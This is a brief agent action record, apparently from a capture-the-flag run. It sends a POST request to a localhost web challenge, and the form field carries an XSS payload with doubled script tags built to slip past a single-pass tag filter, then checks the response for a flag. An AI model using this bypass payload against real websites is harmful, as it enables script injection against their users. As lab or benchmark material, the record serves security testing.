# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"\u003c\u003cscript\u003escript\u003ealert('XSS')\u003c\u003c/script\u003e/script\u003e"},"keyword":"flag","max-body-size":6144,"method":"POST","url":"http://127.0.0.1:32809/page"},"identifier":"xss_double_lt_script"}
```

